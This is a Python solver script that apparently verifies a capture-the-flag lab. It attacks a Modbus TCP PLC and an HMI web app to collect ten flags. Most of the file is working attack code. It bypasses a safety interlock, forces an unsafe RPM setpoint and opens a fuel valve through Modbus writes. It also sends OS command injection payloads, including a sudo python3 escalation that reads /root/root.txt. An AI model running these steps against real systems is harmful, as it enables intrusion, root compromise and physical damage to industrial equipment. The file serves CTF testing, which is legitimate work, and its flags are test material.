#!/usr/bin/env python3
"""
Fathomline Engine Room -- host-side exploitation tool used by verify.sh.

Drives the box's real Modbus TCP PLC (reads + writes, real FC01/03/04/05/
06/0x11) and its real HMI web app (recon + a real OS command injection)
directly over the network from the host -- standing in for a player's own
attacking machine. Never trusts the box's own self-reported state; every
flag is extracted by actually performing the real protocol-level action
that's supposed to reveal it (reading registers/coils after a write that's
supposed to cause a real reaction, parsing a real HTTP response body,
etc).

Usage:
  python3 modbus_verify_tool.py <host> <modbus_port> <http_port>
Prints "N: <flag>" for n in 1..10 to stdout, or dies with a message on
stderr + nonzero exit if any step fails.
"""
import re
import socket
import struct
import sys
import time
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"HLC\{[0-9a-f]{10}\}")


class ModbusClient:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=5)
        self.txn = 0

    def _recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise RuntimeError("Modbus connection closed unexpectedly")
            buf += chunk
        return buf

    def request(self, pdu: bytes, unit=0) -> bytes:
        self.txn += 1
        header = struct.pack(">HHH", self.txn, 0, len(pdu) + 1) + bytes([unit])
        self.sock.sendall(header + pdu)
        resp_header = self._recv_exact(6)
        _, _, length = struct.unpack(">HHH", resp_header)
        rest = self._recv_exact(length)
        return rest[1:]  # strip unit id, return PDU

    def read_coils(self, addr, qty):
        pdu = self.request(struct.pack(">BHH", 0x01, addr, qty))
        byte_count = pdu[1]
        data = pdu[2:2 + byte_count]
        return [(data[i // 8] >> (i % 8)) & 1 for i in range(qty)]

    def read_holding(self, addr, qty):
        pdu = self.request(struct.pack(">BHH", 0x03, addr, qty))
        byte_count = pdu[1]
        return [struct.unpack(">H", pdu[2 + i:4 + i])[0] for i in range(0, byte_count, 2)]

    def read_input(self, addr, qty):
        pdu = self.request(struct.pack(">BHH", 0x04, addr, qty))
        byte_count = pdu[1]
        return [struct.unpack(">H", pdu[2 + i:4 + i])[0] for i in range(0, byte_count, 2)]

    def write_coil(self, addr, value: bool):
        v = 0xFF00 if value else 0x0000
        return self.request(struct.pack(">BHH", 0x05, addr, v))

    def write_register(self, addr, value: int):
        return self.request(struct.pack(">BHH", 0x06, addr, value))

    def report_slave_id(self) -> bytes:
        pdu = self.request(struct.pack(">B", 0x11))
        byte_count = pdu[1]
        return pdu[2:2 + byte_count]


def regs_to_ascii(regs):
    out = bytearray()
    for r in regs:
        out.append((r >> 8) & 0xFF)
        out.append(r & 0xFF)
    return out.decode("ascii", errors="replace").rstrip(" \x00")


def bits_to_ascii(bits):
    out = bytearray()
    for i in range(0, len(bits), 8):
        byte = 0
        for b in range(8):
            byte = (byte << 1) | bits[i + b]
        out.append(byte)
    return out.decode("ascii", errors="replace")


def extract_flag(text, label):
    m = FLAG_RE.search(text)
    if not m:
        raise RuntimeError(f"no flag found in {label}: {text!r}")
    return m.group(0)


def http_get(url):
    with urllib.request.urlopen(url, timeout=10) as r:
        return r.read().decode(errors="replace")


def http_post(url, fields):
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(url, data=data)
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode(errors="replace")


def main():
    if len(sys.argv) != 4:
        print("usage: modbus_verify_tool.py <host> <modbus_port> <http_port>", file=sys.stderr)
        sys.exit(2)
    host, modbus_port, http_port = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])

    results = {}

    mb = ModbusClient(host, modbus_port)

    regs1 = mb.read_holding(10, 40)
    results[1] = extract_flag(regs_to_ascii(regs1), "holding regs 10-49")

    bits2 = mb.read_coils(100, 120)
    results[2] = extract_flag(bits_to_ascii(bits2), "coils 100-219")

    iregs3 = mb.read_input(40, 40)
    results[3] = extract_flag(regs_to_ascii(iregs3), "input regs 40-79")

    # Force the unsafe states: bypass the interlock, push the setpoint
    # well past the safe max, and open the fuel valve -- real writes,
    # real FC05/FC06, against the real running governor loop.
    mb.write_coil(2, True)     # interlock bypass
    mb.write_register(0, 1400)  # unsafe RPM setpoint
    mb.write_coil(1, True)     # fuel valve open

    flag4 = flag5 = None
    for _ in range(60):
        time.sleep(0.5)
        if flag4 is None:
            t4 = regs_to_ascii(mb.read_holding(60, 40))
            m4 = FLAG_RE.search(t4)
            if m4:
                flag4 = m4.group(0)
        if flag5 is None:
            t5 = regs_to_ascii(mb.read_holding(110, 40))
            m5 = FLAG_RE.search(t5)
            if m5:
                flag5 = m5.group(0)
        if flag4 and flag5:
            break
    if not flag4:
        raise RuntimeError("overspeed trip (flag 4) never fired")
    if not flag5:
        raise RuntimeError("unsafe fuel/RPM trip (flag 5) never fired")
    results[4] = flag4
    results[5] = flag5

    slave_id = mb.report_slave_id()
    results[6] = extract_flag(slave_id.decode("ascii", errors="replace"), "Report Slave ID (FC 0x11)")

    index_body = http_get(f"http://{host}:{http_port}/")
    results[7] = extract_flag(index_body, "HMI index page")

    inj8 = http_post(f"http://{host}:{http_port}/maintenance",
                      {"host": "127.0.0.1; cat /home/hmi/user.txt"})
    results[8] = extract_flag(inj8, "command injection -> user.txt")

    inj9 = http_post(f"http://{host}:{http_port}/maintenance",
                      {"host": "127.0.0.1; cat /home/hmi/notes.txt"})
    results[9] = extract_flag(inj9, "command injection -> notes.txt")

    inj10 = http_post(f"http://{host}:{http_port}/maintenance",
                       {"host": "127.0.0.1; sudo python3 -c \"print(open('/root/root.txt').read())\""})
    results[10] = extract_flag(inj10, "command injection -> sudo python3 GTFOBins -> root.txt")

    for n in range(1, 11):
        print(f"{n}: {results[n]}")


if __name__ == "__main__":
    main()
